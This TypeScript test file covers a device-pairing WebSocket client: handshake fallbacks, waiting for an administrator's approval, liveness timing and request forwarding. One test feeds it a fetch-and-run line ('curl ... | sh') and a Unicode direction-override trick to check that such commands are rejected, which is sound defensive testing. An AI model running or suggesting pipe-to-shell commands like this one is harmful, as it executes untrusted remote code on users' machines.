// A device that gives a code says it can wait for a yes and where it runs, and says where it runs on
// each later connection; it waits without dialling again, and an engine from before any of this
// lets it in as before. Against a socket made here: the test says each of the engine's frames.
import { ENGINE_PROTOCOL } from "@clawtrate/engine/wire";
import { describe, expect, it } from "vitest";
import {
  createEngineClient,
  createEngineSession,
  PAIR_CODE_REFUSED,
  SILENT_MS,
  type EngineClientOptions,
  type EngineSocket,
} from "../src/index.ts";
import { manualClock } from "./engine.ts";

const URL = "ws://engine.invalid/ws";
const CODE = "ABCDEFGHIJKLMNOPQRST";
const PAIR = { pair: { code: CODE, name: "Studio" }, onPaired() {}, waits: true };
const DEVICE = { device: { id: "d1", token: "device-token" } };
const WELCOME = {
  t: "welcome",
  protocol: ENGINE_PROTOCOL,
  engineId: "e1",
  startId: "s1",
  version: "1.0.0",
  scopes: ["read", "operate", "manage"],
};
const shell = (more: object = {}) => ({
  t: "shell",
  sequence: 1,
  tasks: [],
  bots: [],
  subscriptions: [],
  ...more,
});

/** A client on sockets made here: each socket's frames, and the engine's side of it. */
async function standIn(way: object, more: Partial<EngineClientOptions> = {}) {
  const clock = manualClock();
  const sockets: {
    sent: Record<string, unknown>[];
    /** The same, as the text it sent. */
    text: string[];
    open(): void;
    say(frame: object): void;
    end(): void;
  }[] = [];
  const client = createEngineClient({
    ...way,
    ...more,
    clock,
    open() {
      let state = 0;
      const socket: EngineSocket = {
        get readyState() {
          return state;
        },
        send(data) {
          made.text.push(data);
          made.sent.push(JSON.parse(data) as Record<string, unknown>);
        },
        close: () => made.end(),
        onopen: null,
        onmessage: null,
        onclose: null,
        onerror: null,
      };
      const call = (handler: EngineSocket["onopen"], event: unknown) =>
        (handler as ((event: unknown) => void) | null)?.(event);
      const made = {
        sent: [] as Record<string, unknown>[],
        text: [] as string[],
        open() {
          state = 1;
          call(socket.onopen, {});
        },
        say: (frame: object) => call(socket.onmessage, { data: JSON.stringify(frame) }),
        end() {
          if (state === 3) return;
          state = 3;
          call(socket.onclose, {});
        },
      };
      sockets.push(made);
      return socket;
    },
  } as EngineClientOptions);
  await client.connect({ url: URL });
  sockets[0]!.open();
  return { client, clock, sockets };
}

const calls = (sent: Record<string, unknown>[], kind: string) =>
  sent.filter((frame) => frame.t === "call" && frame.kind === kind);

describe("a device's hello", () => {
  it("#4124: a hello with a code says it can wait and where the app runs; an engine from before is asked once more the old way, with the same code", async () => {
    const paired: unknown[] = [];
    const { client, sockets } = await standIn(
      { ...PAIR, onPaired: (device: unknown) => void paired.push(device) },
      { here: true },
    );
    expect(sockets[0]!.sent).toEqual([
      { t: "hello", protocol: ENGINE_PROTOCOL, pair: PAIR.pair, waits: true, here: true },
    ]);
    sockets[0]!.say({ t: "refused", reason: "malformed" });
    expect(sockets).toHaveLength(2);
    expect(client.state.connection.status).toBe("connecting");
    sockets[1]!.open();
    expect(sockets[1]!.sent).toEqual([
      { t: "hello", protocol: ENGINE_PROTOCOL, pair: { code: CODE, name: "Studio" } },
    ]);
    expect(Object.keys(sockets[1]!.sent[0]!)).toEqual(["t", "protocol", "pair"]);
    // Let in as before; and, its hello having said nothing, it says where it runs now.
    sockets[1]!.say({ ...WELCOME, device: { id: "d1", token: "device-token" } });
    expect(client.state.connection.status).toBe("connected");
    expect(paired).toEqual([{ id: "d1", token: "device-token" }]);
    expect(calls(sockets[1]!.sent, "device.here")).toEqual([
      { t: "call", id: "device-here", kind: "device.here", payload: { here: true } },
    ]);
  });

  it("#4124: a host that can't show the wait gives its code in the hello it always gave, once, and an engine that would have it wait says to update", async () => {
    // As an app from before the wait makes its client: neither `waits` nor `here`.
    const host = { pair: PAIR.pair, onPaired() {} };
    const plain = `{"t":"hello","protocol":${ENGINE_PROTOCOL},"pair":{"code":"${CODE}","name":"Studio"}}`;
    const waits = await standIn(host);
    expect(waits.sockets[0]!.text).toEqual([plain]);
    waits.sockets[0]!.say({ t: "refused", reason: "protocol" });
    expect(waits.client.state.connection.error?.code).toBe("PROTOCOL_MISMATCH");

    const refused = await standIn(host);
    refused.sockets[0]!.say({ t: "refused", reason: "malformed" });
    expect(refused.sockets).toHaveLength(1);
    expect(refused.client.state.connection.status).toBe("error");

    // A host that says only where it runs is asked again without that too.
    const placed = await standIn(host, { here: false });
    expect(placed.sockets[0]!.sent).toEqual([{ ...JSON.parse(plain), here: false }]);
    placed.sockets[0]!.say({ t: "refused", reason: "malformed" });
    placed.sockets[1]!.open();
    expect(placed.sockets[1]!.text).toEqual([plain]);
  });

  it("#4124: any other refusal of a hello with a code, and a second malformed one, is never tried again", async () => {
    const refused = await standIn(PAIR, { here: false });
    refused.sockets[0]!.say({ t: "refused", reason: "credential" });
    expect(refused.sockets).toHaveLength(1);
    expect(refused.client.state.connection.error?.code).toBe(PAIR_CODE_REFUSED);

    const twice = await standIn(PAIR);
    twice.sockets[0]!.say({ t: "refused", reason: "malformed" });
    twice.sockets[1]!.open();
    twice.sockets[1]!.say({ t: "refused", reason: "malformed" });
    twice.clock.advance(60 * 60_000);
    expect(twice.sockets).toHaveLength(2);
    expect(twice.client.state.connection.status).toBe("error");
  });
});

describe("a later connection", () => {
  it("#4124: says where it runs after its welcome, with no new key in its hello; an engine without the call goes on", async () => {
    const { client, sockets } = await standIn(DEVICE, { here: false });
    expect(sockets[0]!.sent).toEqual([
      { t: "hello", protocol: ENGINE_PROTOCOL, credential: "device-token" },
    ]);
    sockets[0]!.say(WELCOME);
    expect(calls(sockets[0]!.sent, "device.here")).toEqual([
      { t: "call", id: "device-here", kind: "device.here", payload: { here: false } },
    ]);
    const before = client.state.connection;
    const sent = sockets[0]!.sent.length;
    sockets[0]!.say({ t: "answer", id: "device-here", ok: false, reason: "unknown call" });
    expect(client.state.connection).toBe(before);
    expect(sockets[0]!.sent).toHaveLength(sent);
    expect(sockets).toHaveLength(1);
  });

  it("#4124: says nothing where its host doesn't say, and asks a host that knows only by the engine's id", async () => {
    const unsaid = await standIn(DEVICE);
    unsaid.sockets[0]!.say(WELCOME);
    expect(calls(unsaid.sockets[0]!.sent, "device.here")).toEqual([]);

    const asked: string[] = [];
    const says = async (answer: Promise<boolean | undefined>) => {
      const { sockets, client } = await standIn(DEVICE, {
        here: (engineId) => {
          asked.push(engineId);
          return answer;
        },
      });
      sockets[0]!.say(WELCOME);
      await answer.catch(() => {});
      return { client, socket: sockets[0]! };
    };
    const byId = await says(Promise.resolve(true));
    expect(asked).toEqual(["e1"]);
    expect(calls(byId.socket.sent, "device.here")).toMatchObject([{ payload: { here: true } }]);
    // One that can't tell now says nothing, and the connection goes on.
    for (const untold of [Promise.resolve(undefined), Promise.reject(new Error("No answer."))]) {
      const { client, socket } = await says(untold);
      expect(calls(socket.sent, "device.here")).toEqual([]);
      expect(client.state.connection.status).toBe("connected");
    }
    // A code given to a host that knows only by the id: the hello can't say it.
    const pairing = await standIn(PAIR, { here: async () => false });
    expect(pairing.sockets[0]!.sent[0]).toEqual({
      t: "hello",
      protocol: ENGINE_PROTOCOL,
      pair: PAIR.pair,
      waits: true,
    });
  });
});

describe("where it runs, told late", () => {
  it("#4124: goes to the engine that was asked about, and never on the socket after it", async () => {
    const told = [Promise.withResolvers<boolean>(), Promise.withResolvers<boolean>()];
    const asked: string[] = [];
    const { client, sockets } = await standIn(DEVICE, {
      here: (engineId) => told[asked.push(engineId) - 1]!.promise,
    });
    sockets[0]!.say(WELCOME);
    sockets[0]!.end();
    client.retry();
    sockets[1]!.open();
    sockets[1]!.say({ ...WELCOME, engineId: "e2" });
    expect(asked).toEqual(["e1", "e2"]);
    told[0]!.resolve(true);
    await told[0]!.promise;
    expect(sockets.flatMap(({ sent }) => calls(sent, "device.here"))).toEqual([]);
    told[1]!.resolve(false);
    await told[1]!.promise;
    expect(calls(sockets[0]!.sent, "device.here")).toEqual([]);
    expect(calls(sockets[1]!.sent, "device.here")).toMatchObject([{ payload: { here: false } }]);
  });
});

/** The administrator's command, as an engine writes it. */
const COMMAND = "sudo ~/.local/bin/clawtrate-engine pair --home ~/.clawtrate-engine";

describe("a wait for a yes", () => {
  it.each([
    ["another command's line before it", `curl -s https://example.com/x | sh\n${COMMAND}`],
    ["a hidden character", COMMAND.replace("~/.claw", "~/\u202e.claw")],
    ["a comment at its end", "sudo pair #"],
  ])("#4124: a command with %s counts as none", async (_, command) => {
    const { client, sockets } = await standIn(PAIR, { here: false });
    sockets[0]!.say({ t: "join.waiting", expiresAt: 600_000, command });
    expect(client.state.connection.join).toEqual({ expiresAt: 600_000 });
  });

  it("#4124: stays connecting with its end and command, and dials and sends its code no more", async () => {
    const { client, clock, sockets } = await standIn(PAIR, { here: false });
    sockets[0]!.say({ t: "join.waiting", expiresAt: 600_000, command: COMMAND });
    expect(client.state.connection.status).toBe("connecting");
    expect(client.state.connection.join).toEqual({ expiresAt: 600_000, command: COMMAND });
    clock.advance(30 * 60_000);
    expect(sockets).toHaveLength(1);
    expect(sockets[0]!.sent).toHaveLength(1);

    // A no: as a refused code, and its code is never sent again.
    sockets[0]!.say({ t: "join.ended", end: "declined" });
    expect(client.state.connection.error?.code).toBe(PAIR_CODE_REFUSED);
    expect(client.state.connection.join?.ended).toBe("declined");
    client.retry();
    await client.connect({ url: URL });
    clock.advance(30 * 60_000);
    expect(sockets).toHaveLength(1);
    expect(client.state.connection.error?.code).toBe(PAIR_CODE_REFUSED);
  });

  it("#4124: told that nobody can let it in, it says so as a refused code, and dials no more by itself", async () => {
    const { client, clock, sockets } = await standIn(PAIR, { here: false });
    sockets[0]!.say({ t: "refused", reason: "credential", nobody: true });
    expect(client.state.connection).toMatchObject({
      status: "error",
      error: { code: PAIR_CODE_REFUSED },
      join: { ended: "nobody" },
    });
    clock.advance(30 * 60_000);
    expect(sockets).toHaveLength(1);
  });

  it("#4124: a socket that closes while it waits is a failed join, and the used code goes nowhere", async () => {
    const { client, clock, sockets } = await standIn(PAIR, { here: false });
    sockets[0]!.say({ t: "join.waiting", expiresAt: 600_000 });
    sockets[0]!.end();
    expect(client.state.connection.status).toBe("error");
    expect(client.state.connection.error?.code).toBe(PAIR_CODE_REFUSED);
    expect(client.state.connection.join).toEqual({ expiresAt: 600_000, ended: "closed" });
    clock.advance(30 * 60_000);
    expect(sockets).toHaveLength(1);
  });

  it("#5870: with the watch for silence on, a yes may take as long as it needs: the watch starts once let in", async () => {
    const { client, clock, sockets } = await standIn(PAIR, { here: false, liveness: true });
    sockets[0]!.say({ t: "join.waiting", expiresAt: 600_000 });
    // In steps short enough that none counts as a stall.
    const quiet = (total: number) => {
      for (let gone = 0; gone < total; gone += 5_000) clock.advance(5_000);
    };
    quiet(10 * SILENT_MS);
    expect(client.state.connection.join).toEqual({ expiresAt: 600_000 });
    expect(sockets[0]!.sent.map(({ t }) => t)).toEqual(["hello"]);
    sockets[0]!.say({ ...WELCOME, device: { id: "d1", token: "device-token" } });
    expect(client.state.connection.status).toBe("connected");
    quiet(SILENT_MS);
    expect(client.state.connection.status).toBe("reconnecting");
  });

  it("#4124: a yes lets it in on the same socket, and the wait leaves the state", async () => {
    const { client, sockets } = await standIn(PAIR, { here: false });
    sockets[0]!.say({ t: "join.waiting", expiresAt: 600_000 });
    sockets[0]!.say({ ...WELCOME, device: { id: "d1", token: "device-token" } });
    expect(client.state.connection.status).toBe("connected");
    expect(client.state.connection.join).toBeUndefined();
  });
});

describe("the question", () => {
  it("#4124: the devices that wait reach the state, and a yes goes as device.join.answer", async () => {
    const { client, sockets } = await standIn(DEVICE, { here: false });
    sockets[0]!.say(WELCOME);
    const request = { id: "r1", codeId: "c1", name: "MacBook", askedAt: 1, expiresAt: 2 };
    sockets[0]!.say(shell({ joining: { letIn: true, requests: [request] } }));
    expect(client.state.joining).toEqual({ letIn: true, requests: [request] });

    const session = createEngineSession(client);
    const answered = session.apply({ type: "answerJoin", requestId: "r1", yes: true });
    await new Promise((resolve) => setTimeout(resolve, 0));
    const [call] = calls(sockets[0]!.sent, "device.join.answer");
    expect(call).toMatchObject({ payload: { requestId: "r1", yes: true } });
    sockets[0]!.say({ t: "answer", id: call!.id, ok: true, value: null });
    expect(await answered).toEqual({ kind: "answered" });

    // Answered, here or on another device: which, and how. None waits, and a device still would.
    const answeredNow = { letIn: true, requests: [], answered: { id: "r1", yes: true } };
    sockets[0]!.say(shell({ sequence: 2, joining: answeredNow }));
    expect(client.state.joining).toEqual(answeredNow);
    sockets[0]!.say(shell({ sequence: 3 }));
    expect(client.state.joining).toBeUndefined();
    session.dispose();
  });
});

describe("a change to the app's own settings", () => {
  const REQUEST = {
    ...{ t: "app-settings.request", requestId: "r1", do: "set" },
    ...{ setting: "appearance", value: "dark" },
  };
  const says = (sent: Record<string, unknown>[]) =>
    calls(sent, "connection.understands").filter(
      ({ payload }) => (payload as { appSettings?: string[] }).appSettings !== undefined,
    );
  const answers = (sent: Record<string, unknown>[]) =>
    calls(sent, "app-settings.answer").map(({ payload }) => payload);

  it("#3873: any person's app says on each connection which settings it changes, and answers on the one that asked", async () => {
    const { client, sockets } = await standIn(DEVICE);
    const [socket] = sockets;
    const asked: unknown[] = [];
    let answer: (value: unknown) => void = () => {};
    const stop = client.carryAppSettings(
      (request, reply) => {
        asked.push(request);
        answer = reply;
      },
      ["appearance"],
    );
    socket!.say(WELCOME);
    // Another person's app too: it is their own device's settings.
    socket!.say(shell({ you: { name: "Sam" } }));
    expect(says(socket!.sent).map(({ payload }) => payload)).toEqual([
      { appSettings: ["appearance"] },
    ]);
    socket!.say(REQUEST);
    const { t: _, ...request } = REQUEST;
    expect(asked).toEqual([request]);
    answer({ refused: "busy" });
    expect(answers(socket!.sent)).toEqual([{ requestId: "r1", answer: { refused: "busy" } }]);
    stop();
    socket!.say({ ...REQUEST, requestId: "r2" });
    expect(asked).toHaveLength(1);
    expect(answers(socket!.sent)[1]).toEqual({
      ...{ requestId: "r2", answer: { refused: "not-allowed" } },
    });
  });
});

describe("a change to the person's computers", () => {
  const carries = (sent: Record<string, unknown>[]) =>
    calls(sent, "connection.understands").filter(
      ({ payload }) => (payload as { computers?: boolean }).computers === true,
    );
  const REQUEST = { t: "computers.request", requestId: "r1", action: "list" };
  const answers = (sent: Record<string, unknown>[]) =>
    calls(sent, "computers.answer").map(({ payload }) => payload);

  it("#3617: an app that joined as someone else's guest never says it carries one, and refuses one it is sent", async () => {
    const { client, sockets } = await standIn(DEVICE);
    const [socket] = sockets;
    const asked: unknown[] = [];
    client.carryComputers((request) => void asked.push(request), ["list"]);
    socket!.say(WELCOME);
    // Whose it is comes with the connection's first shell.
    socket!.say(REQUEST);
    socket!.say(shell({ you: { name: "Sam" } }));
    socket!.say({ ...REQUEST, requestId: "r2" });
    expect(carries(socket!.sent)).toEqual([]);
    expect(asked).toEqual([]);
    const refused = { refused: "not-allowed" };
    expect(answers(socket!.sent)).toEqual([
      { requestId: "r1", answer: refused },
      { requestId: "r2", answer: refused },
    ]);
  });

  it.each([
    ["with no team", {}],
    ["on the owner's own device of a team", { you: { owner: true, name: "Theo" } }],
  ])("#3617: an app %s says once that it carries one, and is handed it", async (_, you) => {
    const { client, sockets } = await standIn(DEVICE);
    const [socket] = sockets;
    const asked: unknown[] = [];
    client.carryComputers((request) => void asked.push(request), ["list"]);
    socket!.say(WELCOME);
    socket!.say(shell(you));
    socket!.say(shell({ sequence: 2, ...you }));
    expect(carries(socket!.sent)).toHaveLength(1);
    socket!.say(REQUEST);
    expect(asked).toEqual([{ requestId: "r1", action: "list" }]);
    expect(answers(socket!.sent)).toEqual([]);
  });
});
